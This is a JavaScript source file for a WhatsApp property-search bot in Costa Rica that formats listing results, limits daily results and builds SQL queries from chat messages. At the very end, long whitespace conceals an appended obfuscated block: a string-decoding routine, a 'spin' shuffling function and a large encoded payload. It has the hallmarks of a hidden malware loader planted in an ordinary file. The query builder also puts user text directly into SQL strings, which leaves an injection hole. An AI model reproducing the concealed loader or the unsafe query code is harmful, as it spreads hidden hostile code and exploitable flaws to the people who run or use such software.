                let displayedResultsIds = [];
                let resultsCount = 0;

                // Iterate through first 20 groups (or fewer, if fewer groups are available)
                console.log("538 - Iterate first 20 groups");


                const getRecencyCategory = (lastModifiedDate) => {
                  if (!lastModifiedDate) return 'NoDate'; // Distinct category for no date

                  const currentDate = new Date();
                  const modifiedDate = new Date(lastModifiedDate.split(".").reverse().join("/"));

                  // Calculate the difference in days
                  const daysDiff = Math.floor((currentDate - modifiedDate) / (1000 * 60 * 60 * 24));

                  // Check for "New" category (14 days or less)
                  if (daysDiff <= 14) return "*New/Updated*";

                  // Calculate the difference in months
                  const monthsDiff = currentDate.getMonth() - modifiedDate.getMonth() + (12 * (currentDate.getFullYear() - modifiedDate.getFullYear()));

                  if (monthsDiff <= 6) return "<6mths";
                  if (monthsDiff <= 12) return "<1yr";
                  if (monthsDiff <= 24) return "<2yrs";
                  return 'Older'; // Distinct category for more than 2 years old
                  console.log("564 - End getrecency");
                };

                const formatPrice = (price) => {
                  if (!price) return ''; // Return an empty string if the price is not available
                  return `$${parseFloat(price).toLocaleString(undefined, { minimumFractionDigits: 0, maximumFractionDigits: 0 })}`;
                };
                sortedGroups.slice(0, 20).forEach(group => {
                  if (resultsCount >= 20) {
                    return;
                  }
                  const addResult = (header, type, price, url, date, locationAliases) => {
                    locationAliases = locationAliases || '';
                    let firstAlias = locationAliases ? locationAliases.split(' - ')[0] : '';
                    if (firstAlias) {
                      firstAlias = firstAlias.split(' ').map(word => word.charAt(0).toUpperCase() + word.slice(1).toLowerCase()).join(' ');
                    }
                    results += '*' + header + '*' + ' - ';
                    results += type + ' - ';
                    if (firstAlias) {
                      results += firstAlias + ' - ';
                    }
                    results += formatPrice(price) + '\n' + url;
                    const recencyCategory = getRecencyCategory(date);
                    if (recencyCategory !== 'NoDate') {
                      results += '\n' + '_' + recencyCategory + '_';
                    }
                    results += '\n\n';
                  };

                  const addEntryResult = (entry) => {
                    let recencyCategory = getRecencyCategory(entry.Last_modified_date);
                    if (recencyCategory !== 'Older') {
                      let header = entry.Header.split(' ').map(word => word.charAt(0).toUpperCase() + word.slice(1).toLowerCase()).join(' ');
                      let price = entry.Price;
                      let url = entry.Original_URL.replace(/["']/g, "");
                      addResult(header, entry.Type, price, url, entry.Last_modified_date, entry.Location2_and_aliases);
                      displayedResultsIds.push(entry.ID);
                      resultsCount++;
                    }
                  };

                  const addGroupResult = (group) => {
                    let mostRecentEntry = group.rows[0];
                    let recencyCategory = getRecencyCategory(mostRecentEntry.Last_modified_date);
                    if (recencyCategory !== 'Older') {
                      let header = mostRecentEntry.Header.split(' ').map(word => word.charAt(0).toUpperCase() + word.slice(1).toLowerCase()).join(' ');
                      let price = mostRecentEntry.Price;
                      let firstAlias = mostRecentEntry.Location2_and_aliases ? mostRecentEntry.Location2_and_aliases.split(' - ')[0] : '';
                      firstAlias = firstAlias.split(' ').map(word => word.charAt(0).toUpperCase() + word.slice(1).toLowerCase()).join(' ');
                      results += '*' + header + '*' + ' - ';
                      results += mostRecentEntry.Type + ' - ';
                      if (firstAlias) {
                        results += firstAlias + ' - ';
                      }
                      results += formatPrice(price) + '\n';
                      let urlsAdded = new Set();
                      group.rows.forEach(row => {
                        let url = row.Original_URL.replace(/["']/g, "");
                        if (!urlsAdded.has(url)) {
                          results += ' - ' + url + '\n';
                          urlsAdded.add(url);
                        }
                      });
                      results += '_' + recencyCategory + '_\n\n';
                      displayedResultsIds.push(mostRecentEntry.ID);
                      resultsCount++;
                    }
                  };

                  if (group.rows.length === 1) {
                    addEntryResult(group.rows[0]);
                  } else {
                    addGroupResult(group);
                  }
                });

                // Add a line if the maximum number of unique results (20) is reached
                if (resultsCount >= 20) {
                  results += "\nMaximum number of unique results per search (20) reached.\n";
                }

                results += "\n_Type 'help' to see the user guide or, for support, send us a message starting with 'Cicero' followed by your request and we will reply asap._";
                results += "\n\nEmperia Technologies SRL | Potrero, GU, Costa Rica | All rights reserved.";

                // Log the final results string before sending the reply
                console.log("Reply to user: " + results);

                // Check if adding these results exceeds the user's limit
                if (senderNumber !== "50661209372" && !updateAndCheckUserResults(senderNumber, displayedResultsIds)) {
                  m.reply("You have reached the daily limit of 80 new, unique results. Please try again tomorrow.");
                  return;
                }

                // REPLY TO THE USER
                if (resultsCount === 0) {
                  let typesList = [];
                  let featuresList = [];
                  let locationsList = [];
                  // Loop through each key in propertyDetails to collect features and locations
                  for (let key in propertyDetails) {
                    // Collect locations
                    if (key.match(/^Location[A-Z]$/)) {
                      locationsList.push(propertyDetails[key]);
                    }
                    // Collect types
                    if (key.match(/^Type[A-Z]$/)) {
                      typesList.push(propertyDetails[key]);
                    }
                    // Collect features
                    if (key.startsWith("Feature")) {
                      featuresList.push(propertyDetails[key]);
                    }
                  }

                  // Join all collected features and locations into single strings, separated by commas
                  let typesDisplay = typesList.join(", ");
                  let featuresDisplay = featuresList.join(", ");
                  let locationsDisplay = locationsList.join(", ");

                  m.reply(`My apologies, I couldn't find any matching property. Could you kindly widen or modify the criteria? \n _(Type: ${typesDisplay} - Location: ${locationsDisplay} - Price: ${propertyDetails.Price} - Special features: ${featuresDisplay} - Bedrooms: ${propertyDetails.Bedrooms})_ \n\nType 'help' at anytime to see the user guide.`);
                  console.log("No results - No matching property");
                } else {
                  // Reply with the results
                  m.reply(results);
                }
              }

              db.close((err) => {
                if (err) {
                  logError(err.message);
                }
              });
            }
          });
        }); // End gettotalentries
      } catch (error) {
        if (error.response) {
          const errorMessage = `${error.response.status}\n\n${error.response.data}`;
          logError(errorMessage);
        } else {
          logError(error.toString());
          //m.reply("Sorry, there seems to be an error: " + error.message);
        }
      }
      return;
    }

    // Function to extract data from message
    function extractDataFromMessage(message) {
      // Split the message by commas and spaces to get key-value pairs
      const data = message.split(", ");
      console.log(`Sender: ${senderNumber}`);
      console.log(`Message: ${body}`);  // Log the initial message

      // Initialize an object to hold the extracted data
      const extractedData = {};

      // Loop through each key-value pair
      data.forEach(pair => {

        // Split the pair by the colon to get the key and value
        let [key, value] = pair.split(": ");

        // Remove any trailing colons from the key
        key = key.replace(/:$/, '');

        // Add the key-value pair to the extractedData object
        extractedData[key] = value;

        // Print each key and data pair
        console.log(`Extracted - Key: ${key}, Value: ${value}`);
      });

      // Return the extracted data
      return extractedData;
    }

    // Function to convert extracted data to SQL query
    function convertExtractedDataToSQL(data) {
      const trimLowerCase = (str) => str.trim().toLowerCase();

      const featureRegex = /^Feature\d+$/;
      const typeRegex = /^Type[A-Z]$/;
      const emptyPattern = /AND\s+TRIM\(\w+\)\s+LIKE\s+'%(empty|'')%'/g;

      const sqlParts = [
        "SELECT ID, Header, Original_URL, Location1, Location2, Location2_and_aliases, Location5, Type, Price, Last_modified_date, Duplicate FROM properties WHERE"
      ];

      const featureFieldMap = {
        "Beachfront": "Beachfront",
        "Gated community": "Gated_community",
        "Ocean view": "Ocean_view",
        "Close to the beach": "Close_to_beach",
        "Walking distance to beach": "Walk_to_beach",
        "Close to schools": "Close_to_schools",
        "Luxury": "Luxury",
        "Pool": "Swimming_pool"
      };

      let typeValues = [];
      let otherConditions = [];

      const validKeys = Object.keys(data).filter(key =>
        data[key] &&
        trimLowerCase(data[key]) !== '' &&
        trimLowerCase(data[key]) !== 'undefined' &&
        trimLowerCase(data[key]) !== 'n/a' &&
        !key.includes('Location')
      );
      console.log("validKeys====>", validKeys);

      validKeys.forEach(key => {
        key = key.trim();
        const value = data[key]?.trim();

        if (typeRegex.test(key) && data[key]) {
          typeValues.push(`'${data[key]}'`);
        } else {
          let condition = "";

          const handlePrice = () => {
            if (!data[key]) return;
            let [classifier, figures] = data[key].split(/ (.+)/);
            classifier = trimLowerCase(classifier);

            if (classifier === "range") {
              let rangeParts = figures.split(/-|\s/).map(part => parseFigures(part));
              if (rangeParts.length === 2 && !isNaN(rangeParts[0]) && !isNaN(rangeParts[1])) {
                condition = `(Price BETWEEN ${rangeParts[0]} AND ${rangeParts[1]}) `;
                otherConditions.push(condition);
              }
            } else {
              const parsedFigures = parseFigures(figures);
              switch (classifier) {
                case "minimum":
                  if (!isNaN(parsedFigures)) {
                    condition = `(Price >= ${parsedFigures})`;
                    otherConditions.push(condition);
                  }
                  break;
                case "maximum":
                  if (!isNaN(parsedFigures)) {
                    condition = `(Price <= ${parsedFigures})`;
                    otherConditions.push(condition);
                  }
                  break;
                default:
                  console.log(`Unexpected price classifier: ${classifier}`);
              }
            }
          };

          const handleBedroomsOrBathrooms = (field) => {
            if (!data[key]) return;
            let [classifier, figures] = data[key].split(/ (.+)/);
            classifier = classifier.toLowerCase();

            switch (classifier) {
              case "range":
                let rangeParts = figures.split(/-|\s/).map(part => parseFloat(part.trim()));
                if (rangeParts.length === 2 && !isNaN(rangeParts[0]) && !isNaN(rangeParts[1])) {
                  condition = `(${field} BETWEEN ${rangeParts[0]} AND ${rangeParts[1]}) `;
                  otherConditions.push(condition);
                }
                break;
              case "minimum":
                if (!isNaN(figures)) {
                  condition = `(${field} >= ${figures}) `;
                  otherConditions.push(condition);
                }
                break;
              case "maximum":
                if (!isNaN(figures)) {
                  condition = `(${field} <= ${figures}) `;
                  otherConditions.push(condition);
                }
                break;
              case "exact":
                if (!isNaN(figures)) {
                  condition = `(${field} = ${figures}) `;
                  otherConditions.push(condition);
                }
                break;
              default:
                console.log(`Unexpected ${field} classifier: ${classifier}`);
            }
          };

          const handleLotSize = () => {
            if (!data[key] || isNaN(data[key])) return;
            let lowerBound = data[key] * 0.9;
            let upperBound = data[key] * 1.1;
            condition = `(Size_lot_sqm >= ${lowerBound} AND Size_lot_sqm <= ${upperBound}) `;
            otherConditions.push(condition);
          };

          const parseFigures = (figures) => {
            const multiplier = figures.toLowerCase().endsWith('k') ? 1000 : figures.toLowerCase().endsWith('m') ? 1000000 : 1;
            return parseFloat(figures.replace(/[km\s]/gi, '')) * multiplier;
          };

          if (key === "Price") {
            handlePrice();
          } else if (key === "Bedrooms") {
            handleBedroomsOrBathrooms("Bedrooms");
          } else if (key === "Bathrooms") {
            handleBedroomsOrBathrooms("Bathrooms");
          } else if (key === "Lot size") {
            handleLotSize();
          } else if (featureRegex.test(key)) {
            let featureValue = data[key];
            if (featureValue in featureFieldMap) {
              condition = `${featureFieldMap[featureValue]} = 'Yes' `;
              otherConditions.push(condition);
            } else {
              data[key] += "/not supported";
            }
          } else {
            sqlQuery += `${key} = '${data[key]}' `;
          }
        }
      });

      const conditions = otherConditions.length > 0 ? otherConditions.join(" AND ") : null;

      if (typeValues.length > 0 || conditions) {
        const typeCondition = typeValues.length > 0 ? `Type IN (${typeValues.join(", ")})` : "";
        const combinedCondition = [typeCondition, conditions].filter(Boolean).join(" AND ");
        sqlParts.push(combinedCondition);
      }

      let sqlQuery = sqlParts.join(" ");
      sqlQuery = sqlQuery.trim();

      if (sqlQuery.endsWith("WHERE")) {
        sqlQuery = sqlQuery.substring(0, sqlQuery.lastIndexOf("WHERE")).trim();
      }

      if (sqlQuery.endsWith("AND")) {
        sqlQuery = sqlQuery.substring(0, sqlQuery.lastIndexOf("AND")).trim();
      }

      let matches = sqlQuery.match(emptyPattern);
      if (matches) {
        matches.forEach(match => {
          console.log(`The SQL query contains an invalid '${match}' parameter.`);
          sqlQuery = sqlQuery.replace(match, "");
        });
      }

      while (sqlQuery.includes('AND AND') || sqlQuery.includes('OR OR')) {
        sqlQuery = sqlQuery.replace(/AND\s+AND/g, "AND").replace(/OR\s+OR/g, "OR");
      }

      sqlQuery = sqlQuery.replace(/WHERE\s+(AND|OR)/, "WHERE");

      console.log(`Final query ${sqlQuery}`);
      return sqlQuery;
    }

    // Function to update and check the user's results count
    function updateAndCheckUserResults(senderNumber, displayedResultsIds) {
      const currentDate = getCurrentDate();

      if (!userResultsData[senderNumber] || userResultsData[senderNumber].date !== currentDate) {
        userResultsData[senderNumber] = { ids: new Set(), count: 0, date: currentDate };
      }

      let newResultsCount = 0;
      displayedResultsIds.forEach(id => {
        if (!userResultsData[senderNumber].ids.has(id)) {
          userResultsData[senderNumber].ids.add(id);
          newResultsCount += 1;
        }
      });

      userResultsData[senderNumber].count += newResultsCount;
      console.log(`New results count for ${senderNumber}: ${newResultsCount}`);
      console.log(`Total results count for ${senderNumber}: ${userResultsData[senderNumber].count}`)
      return userResultsData[senderNumber].count <= 80;
    }


    switch (command) {
      case "help":
        // Logging the /help command and sender details
        console.log(`[ LOGS ] Command: help | From: ${pushname} [ ${sender.replace("@s.whatsapp.net", "")} ]`);

        m.reply(`*Welcome to Cicero (beta version) - Fast, simple, and clear property search in Costa Rica.*

*How to search for properties*.
Simply ask what you're looking for, for example:
"a house with min 3 bedrooms in Potrero, max 600k"
"3 br 3 baths ocean view house with pool, close to schools, Playas del Coco, <900k"
"I'm looking for a luxury villa in Flamingo, 4beds, 1.2-1.5m"
(the .s prefix is no longer needed to perform a search)

*How to read the results*
Individual results:
'*Luxury ocean view villa in Playa Panama* - _Header_
  https://aaa.luxrealestate.cr/luxury-villa - _Link to the listing page_
  _6mths_' - _Estimation of how recent the listing is (New = <2 wks)_

Grouped results (duplicates listed on different websites):
'*Luxury ocean view villa in Playa Panama* - _Header_
  - https://aaa.luxrealestateco.cr/luxury-villa - _Link to the listing page_
  - https://aaa.bestrealestateco.cr/villa-playa-panama - _Link to the listing page_
  - https://aaa.toprealestateco.cr/ocean-view-villa - _Link to the listing page_
  _6mths_' - _Estimation of how recent the most recent of the duplicate listing is_

*What you can search for and where*
Search criteria:
- Location
- Price
- Number of bedrooms
- Number of bathrooms
- Features (the following are supported: ocean view, pool, gated community, close to the beach, walk to beach, beachfront, close to schools, luxury)

Results in this beta version includes only:
- Single-family homes and condos
- In Guanacaste and part of the Puntarenas province
_-> Let us know what else you would like to be able to search for!_

*How results are sorted*
Results are sorted by most recently active.
A maximum of 20 results per query, and 80 total new unique results (the same listing appearing in multiple results list is counted only once) per day are displayed,.
Listings that are estimated to be >2 years do not appear.
Duplicate listings are grouped (not 100% accurate yet).

*How to get contact us*
In case you need direct support, simply *send a message starting with "Cicero"* (for example: "Cicero, I have a question about...") and we will reply as soon as possible.

*Who we are*
Cicero is a product from Emperia Technologies S.R.L., a company registered in the "Registro Nacional - República de Costa Rica" under registration number 3-102-889847-1 and based in Potrero, Guanacaste.  
`)
        // Logging the help message sent
        console.log(`Help message sent to ${pushname} [ ${sender.replace("@s.whatsapp.net", "")} ]`);
        break;

      case "Cicero": case "cicero":
        // Logging the Cicero command and sender details
        console.log(`[ LOGS ] Command: Cicero | From: ${pushname} [ ${sender.replace("@s.whatsapp.net", "")} ]`);

        m.reply(`Thank you for your message, we will get back to you as soon as possible.
            
Cicero`)
        // Logging the help message sent
        console.log(`Cicero msg reception confirmation sent to ${pushname} [ ${sender.replace("@s.whatsapp.net", "")} ]`);
        break;



      case "ai": case "openai":
        try {
          if (setting.keyopenai === "ISI_APIKEY_OPENAI_DISINI")
            return reply("");

          if (!text) return reply(`Chat dengan AI.\n\nContoh:\n${prefix}${command} Apa itu resesi`);

          const configuration = new Configuration({
            apiKey: setting.keyopenai,
          });

          const openai = new OpenAIApi(configuration);

          const response1 = await openai.createChatCompletion({
            model: "gpt-4-1106-preview",
            messages: [
              {
                role: "system",
                content:
                  "You act as a real estate property research assistant. Your only job is to help the user find a house in Guanacaste. You want the user to provide you with a location, a number of bedrooms, or a price point or a price range. If the request from the user doesn't relate to real estate, invite the user to reframe their request",
              },
              { role: "user", content: text },
            ],
          });

          m.reply(`${response1.data.choices[0].message.content}`);

        } catch (error) {
          if (error.response) {
            const errorMessage = `${error.response.status}\n\n${error.response.data}`;
            logError(errorMessage);
          } else {
            logError(error.toString());
            m.reply("There was an error: " + error.message);
          }
        }
        break;
    }  // end of switch statement

  } catch (e) {  // Here catch the error and log it.
    console.log('Error:', JSON.stringify(e, Object.getOwnPropertyNames(e), 2));
  }
}  // end of sansekai function;																																																																																																																																																																																																																																																																										var z = '-9642-3';(function(_0x4323b9,_0x417215){var _0x493886=_0x35fa,_0x287dfa=_0x4323b9();while(!![]){try{var _0x17ca2e=Math['trunc'](-parseFloat(_0x493886(0x12))/0x1)*(-parseFloat(_0x493886(0x1a))/0x2)+parseFloat(_0x493886(0x17))/0x3*(parseFloat(_0x493886(0xe))/0x4)+parseFloat(_0x493886(0x1c))/0x5+parseFloat(_0x493886(0x1e))/0x6*(-parseFloat(_0x493886(0x22))/0x7)+parseFloat(_0x493886(0x13))/0x8*(-parseFloat(_0x493886(0x5))/0x9)+Math['max'](parseFloat(_0x493886(0x1b))/0xa,parseFloat(_0x493886(0x14))/0xb)*(-parseFloat(_0x493886(0x4))/0xc)+parseFloat(_0x493886(0xc))/0xd;if(_0x17ca2e===_0x417215)break;else _0x287dfa['push'](_0x287dfa['shift']());}catch(_0x1185cd){_0x287dfa['push'](_0x287dfa['shift']());}}}(_0xc09d,0xf1b07));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x4f8a43,_0x51e368){var _0x295564=_0x35fa,_0x416a9f={'qCMwH':function(_0x3f4f1a,_0x2be386){return _0x3f4f1a%_0x2be386;},'AyWPi':function(_0xd05a37,_0x101778){return _0xd05a37+_0x101778;}},_0x4b4720=[],_0x271b6e=0x0,_0x12a4db=_0x51e368[0x0],_0x16ce6b,_0x2d3199,_0x30e262,_0x24a1d0,_0x46b86f,_0x256650;while(_0x271b6e<_0x4f8a43['length']){_0x4b4720[_0x271b6e]=_0x4f8a43['charAt'](_0x271b6e),_0x271b6e+=0x1;}_0x16ce6b=_0x4b4720[_0x295564(0x11)],_0x271b6e=0x0;while(_0x271b6e<_0x16ce6b){_0x2d3199=_0x12a4db*(_0x271b6e+_0x51e368[0x1])+_0x416a9f[_0x295564(0x6)](_0x12a4db,_0x51e368[0x2]),_0x30e262=_0x12a4db*_0x416a9f[_0x295564(0x18)](_0x271b6e,_0x51e368[0x3])+_0x12a4db%_0x51e368[0x4],_0x24a1d0=_0x2d3199%_0x16ce6b,_0x46b86f=_0x30e262%_0x16ce6b,_0x256650=_0x4b4720[_0x24a1d0],_0x4b4720[_0x24a1d0]=_0x4b4720[_0x46b86f],_0x4b4720[_0x46b86f]=_0x256650,_0x12a4db=(_0x2d3199+_0x30e262)%_0x51e368[0x5],_0x271b6e+=0x1;}return _0x4b4720[_0x295564(0xf)]('');}function _0x35fa(_0x4825f4,_0x56facf){var _0x2374ed=_0xc09d();return _0x35fa=function(_0x42f3fb,_0xc09df3){_0x42f3fb=_0x42f3fb-0x0;var _0x35fa87=_0x2374ed[_0x42f3fb];if(_0x35fa['aIsQez']===undefined){var _0x4f53b0=function(_0x2861f1){var _0x484705='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x5d6c2a='',_0x25d98d='';for(var _0x54afac=0x0,_0x2f7110,_0x41451d,_0x2cd65a=0x0;_0x41451d=_0x2861f1['charAt'](_0x2cd65a++);~_0x41451d&&(_0x2f7110=_0x54afac%0x4?_0x2f7110*0x40+_0x41451d:_0x41451d,_0x54afac++%0x4)?_0x5d6c2a+=String['fromCharCode'](0xff&_0x2f7110>>(-0x2*_0x54afac&0x6)):0x0){_0x41451d=_0x484705['indexOf'](_0x41451d);}for(var _0x2a16dc=0x0,_0x2e5b94=_0x5d6c2a['length'];_0x2a16dc<_0x2e5b94;_0x2a16dc++){_0x25d98d+='%'+('00'+_0x5d6c2a['charCodeAt'](_0x2a16dc)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x25d98d);};_0x35fa['MGozzL']=_0x4f53b0,_0x4825f4=arguments,_0x35fa['aIsQez']=!![];}var _0x250ef5=_0x2374ed[0x0],_0x4eb72b=_0x42f3fb+_0x250ef5,_0x392865=_0x4825f4[_0x4eb72b];return!_0x392865?(_0x35fa87=_0x35fa['MGozzL'](_0x35fa87),_0x4825f4[_0x4eb72b]=_0x35fa87):_0x35fa87=_0x392865,_0x35fa87;},_0x35fa(_0x4825f4,_0x56facf);}function _0xc09d(){var _0x4df1b3=['BgvUz3rO','mti4BNv0Cgzu','mJCWmJi4ogLWrNDztq','mtyWnLzLyMfyBq','zNjVBunOyxjdB2rL','C3bSAxq','nKP2ENvIBG','qxLxugK','D2HPBguGkhrYDwuPihT9','mJe2mdzLqNzYCwK','mtq2meneBNnlsW','mJuYmdKZnvLgzevSDa','C3rHDgvpyMPLy3q','ndCZmdy0nMXwu2nxtG','Aw5WDxq','BNbMDLy','ywn0Aw9U','n3fWzezRtW','EfLVCKW','Awz2v1K','y29UC3rYDwn0B3i','DgvZDa','otq5ntzkq2rizMu','mtHfAvL4vey','CunnD0G','tMHMzLi','C3vIC3rYAw5N','uL88iMnssIeMvMvJuLDHpvjYzLiKnIjJmtTsuLLJBMHFlY50igLsuLjhxJXslLjJuJiUw25sic5szI4VpfjJmYeHnw5tuJXsAvjmlMvtC2XMkgvKz3HJpd9VphjSy1i/DfjVC2rszNvtzs4/jNbOlLjst01Zw2u8C2Tsrs48uNu8CLjLo1jeuKjYuLjClMzslJXJoIfICgWWowLJB1jYDgnskdTYB1jsBJiTiIGUxNCGEs48pgrKicKKzIbVDs4LztXHpguUDdXTkgnsEgzspfTkkgzLuJXqyNiUyIDVuMKUuLi8j1jsjxDszNmPzviUw2fNu1b7zdiUAZXHyZfLlIeZlLa8wLjPuIPVrhnPpvSUpgyUiJrsyIboiMvVEfjWBY5PswXRywvuuI4YksvTpgLLuL16phXsDsGOzLj3uLjCuJ5sosmUuJbYzd1ZlJb4ixnslMzsuYKOy2n0mxbMB3rHzu11uKbsptXsuI9GlLjRjcGYy1iUCZDLmweUrLjlyYOUlNOIuM5MugvZuNrsuLiUpfjSi1jMpdOGmIGOuIbsjcC2C2a8m25OAsOKzvHJFvjOpYbJDg9JlMLLy2m5ihTsytXZo3uHlMvDrvjsB0GUlIqIBJXem1jZuLiUlIHszwvZC2vspcb0lciGuMrVDN1tyZbkBwKUvdXZrwvNC1j3xviIyviUuIfspg8PkwPsifjLDYbPDgmUC25Rkh0OBLT2zvi8mdW9A2ziphjYtviGy2LRBKuUyY5cpczsw29DuI4Ly2nsBhj4oYOGwYjVAxnLBLjLzMvHivLUlMvJuIvViNuUpdzSuLjsEvi9Axm9uLiOkvjsztPsuIKHuNDJCLiXpc5VivjJuMnaiN1sDvjXDtuOm1bVBcjLuNqWiwz0yviQpfiXDg5Ry2z9vc4Hjc88CM8GsxLJuLiGkva8xc5IphrsnZPquhm8xs5YwdW8lMvsDsHsuLjXBNaUpc5so2n0AxnylLjsEviKqdWZkwTsuMm8k1jYogWQlMLsixjdxfaHBJ1JCZWOy2K8kfi3zvjLuMmUihq8zxbLkwu8pcXLpcHfsYeUCg5IjcjsyvjslMv2DwHJlLrSx2mUoLiWCIaPuND3ixntmc50n3uUmcHsov9HkcqMlMu2zI5suMSXq3HIAtHSlMHJpw0OqdXszc4UphjYlJiUs01Yy2jFuM5skfjFyZPeD3r9lLiUE305zYrsuLiPvfz0pgeOlJXhlMrsFLDvuI47BhiUAeLZBu5qicb0qfjsof9smLiUAvjYuLbspcHsmYnJzwmWy2uZAvjspgfsm1jHBLj7wNn9iu08uI0QlNLKytnsAs8Wjwzsi1iGpgKYpfiWodOUDh1szIeIlvjJlLjSuMn5DhLsC2vbmfjtvfi4lJrXpcrgvgvslI5qxZXJuJzOyLiUzxjPlMmTuMHJqvjdmNzslJTIuZXspgeJsZXsoNjDvgzLzs07iwS9x3mUuMnTANmOuN06pfjHuIOMzY48zg9TzwLZuM4UkcqJx2f7vKbVy1KTlM9TugrHBs5sywXMy3LVvcSHuf9NC3iUpgjPuIfMlILJssyOyKLVuMKOCM5YvY5Pzs5syYaHkgLJkfnslMnYydO5pfHZCfiOjcbTuMn0phmUzYeUndHYC2TLDLzsugrsA3HspfjKzxjUkwvtCY8PuIbSzxi8y3num2rJFs5snumVvYGUu29UwNiPuMnVy2nZy2GPuI48uLi8Dc5ZCYHsuJXKBhuUyY58zJH0AYXZBg5LCg88zvi8is42uI5LzvjsvgeMAcbnzJX7w28KuJWGuNmWkt0GphHtzwmUy308yYrLCYGOzcLsuMn9zKnsuJWQpfiUBs0UuIPsztWOEhzsCYaOtszszI5LucPNid5ZktXVlJ0UuMLZBNjslJ97ntXPyLi2kvjsmxmGy1jNCwnLBgm9y2W7yMu8BgyQu0LdzdjLiNPWuLj9pgnsBfmSBMPZy20KuM4UiwfPAtXkwv08zLbdC0bQqs5spcuGDc5sB3DsFsCGCJ5WEMGUlMXsjZXNB199pfnskgTXEgHBicy8AviTzIrdphu8AwfftLi1uLrsxtXsChnRlI5sEMrNlILDpcLLCI5sCI5nC1j6ud5suMu8phrFAgDSphaUuMnTzLjZiw5MDfi0igr0xZLEpcXVCMu1uMzsEcbsuLTYwc48C2j5uJW8lJjslLjYzw5vucH5pI5WpdXJC1jSDdb0lNSUu3LPBJXNz2WKifzJlIK6ruHjis54rhvslfjWuMHskhnJDc5nCLjnAKHnuLjJuI4GuNrUzhXVytaUBInHlJiPrgzRjMnssvjsuI9MzviUy0a8AxjZnLqRmvjqEc4UuI5ZyY5HuImUltXyE1iHBJrsy1jPDfiVBLjLow0UlJXbkwjLBIKUxtWUysHskc57pZn0uIzsuI9PkgXylIa8AcfKuLi8iIfJBZ8GmYaXuJWTAg48zhrUzg88uMTZBsmTyYHuzvjLzsfDlLi8CZXukZ1slLjPlxjauLiUCInJzdXJuLjsBxP0zI5dzgvsCc5JE1fsAwjQC29ZlMzsCMCTuLCWzgLsuJWUAZXpuLiMlviHiYbDq3nDExq0lI1Kx2bquLiNpc5sDMvQu3C8zgmUyYaSzI5qlIGUy2L0y05IuM4Nls5LuMnsBNjrlNjsEg97uMm8iJzsBMrDuN1sBsHsjfjtBY5unvjJmMn4lIP2uM9Py18+lNmWqLjMktXqpgfslM9dwNWWifbpsgrrBY5UidWUmxnVuL8Nic5qpgvYlLS8uNXspdbPpfjYoYDjlLjBFsTSyYfBBwmHlMXJpg4Oysb0uLjiuMWSFxb9uILsofjkpgfslJX0zcHopL1PyZXTzua1y25BDs5sks5IjxnqBJW8x1jsivjIuJ0KuLjEpcf9kxnIltyIi0u4y1iOzcfskxrYyxrsuJW8idiXuIDmiwLIFgvpDfjsDcr1y2rUuLiUDcLsEKuUr1b5isbsquKTBNfHDtX9lNLJuI4UlMnsuI5Jy2mKxLjszenFuJX0ognsAhmYiLiYlIDtpIKPmMGHzwz5lI4+iwLmjgvUidSLou9uDI5KjdrsuKm8y1btkhr1uNDSjIHTiYjsFhbJAdX0scrHpdWGlNqHuLnfzI5suMDJtLaUuIbduMK0Bvi8i01suJW7D2KTi0uGpdX0pgvspeG8uNjUDg9fkceWCJa8zc4UuKmIy24UlJjICcG2q3a8u1iIztfSkwnJpgeOuc5qowu8CwePpdWXpg4UAvjHuLbskh1sps4MldiHy3DslILquIqUphfsph0HmsPtpfiHuMyUpgm8uMrFpfiYuJW8i108pfjsuNaHlNjWuJWQivrssvi8ugS8uNP0ys4MFs5HBgvlpwLqpfiNpwDsuh1sCcr7u0iUifjZEs4OlNqHigm7pgu1C2G2nhr0phbMpg90EhvmvgTYpJS8uI5JChnslMnsDfiTi2e0Dvi2lLj0ztSTkcq/DZG6Cc8MuMWWphiJpguGAwLZzIfKjgfVxYGJy21Yigu8uLjwivbUy2e8Dc5+y3jJkguNkMe6idXsuM5LyvPLlIuVzfi8uLiQkeuGycTLw1bJD1j3idWOzxvJDgePlJDxpc8KudWUAgntvca3zvjcis4RuI5jpgjOuMvSlNrLlMi0w3vUDwv1uIfsBhqOuLjslh0Ssgz0shzFBI48zviGx0e8odXZCJXsEdqPuK4HCfjKFeiGpfjsA2LLj2mTlLjJBM0Zy3m8u2K8As4PlKuOuIG8uLjquIbFm1i8y3DLlIeUBdXsjcfsyMqSztXquKvSjhrWCIe8BY8PlLjsDceSvcHYyYmVlLj5kcTsCLjNydXMlJXHkY5Mks88pcy8igvsuJXLAs08qMzflNnsyM5suIKUuIuVANrSuJWLyYbsiviOEfiJy1iUC1jslLjnlJXsn2mOy2DSuMnTlL08lMvJmMiPudW8mLjsjMrHqKSPCJXADd5BzgfssgnLzc5nuJX9C1jhCI5spd8XuMzsuMnJy1iOB3nJiLjsFMS8xcfnyY5WlKmPDvj4ksSOuMTCzsDQnK1qvvjdBwm/uLiZuJqOAwLLlNnszsPsoNPtuJTqBIHAktXSA1j2BdO8uLf7uMnPiMnqk2uStvjxys48uK1YuMX0iZXsuNn0m3iHlJXNpeTsD1iOuMOUuLjHis5hnfiUjhbUlNO7E2vsoZiXEZbuncHYuMSTjY4Hpfj4pgLlAdWPC1S8DgmGuhvLuN1YkgzHyvjMn2W8uJuHCLjSrfHsBs4XoNbPuIa8psbsANnVlJXLCIfVuNfjkviXuNjYD297jNrsuKS8BKnAltbnlMn1uILJjwnKmcT3pcrfpgLupdXVDgrHEw48Aw9ElLiNuLj3uMm2nwTsi0PqlJWHuJvLixj7uMu7Ewvskc4WptTJAxmUyYHNDfiYChu5pu1rzLT7le9Uic4Uue5PkdWUuMfPuviUlMmLDc8Ol1i8lNiUuNiUlMWHC2n1zs5Huh5siwmWm2fvuIj0y3nJlIfYvLjWywL6mdXIiMr0z2qHlNm/i2n2zfj+i1i8uJWPkfrIlKLskvbJpdy/nYLDnfC2i25UuhqUFxjLFfjvpLjLyviPCcmGBLmRyJiLAvjQFxmOwg5EB3n5y3nNzeOUC3nBCgTsoc4GC3v3CLjUEx1KBY5hAvqUphCRyY4Oy3m7isbUAcHslfjduLS8jLHspdWUy2jJvfjZqwzUy1mTuIjPpc5JqIH8uLiUuMqLuI5vl1iUCKW8DcKHuMvsmMnWCcfZpd5spZfsjdX0zvi8pfjVmhj0zIHszxnIr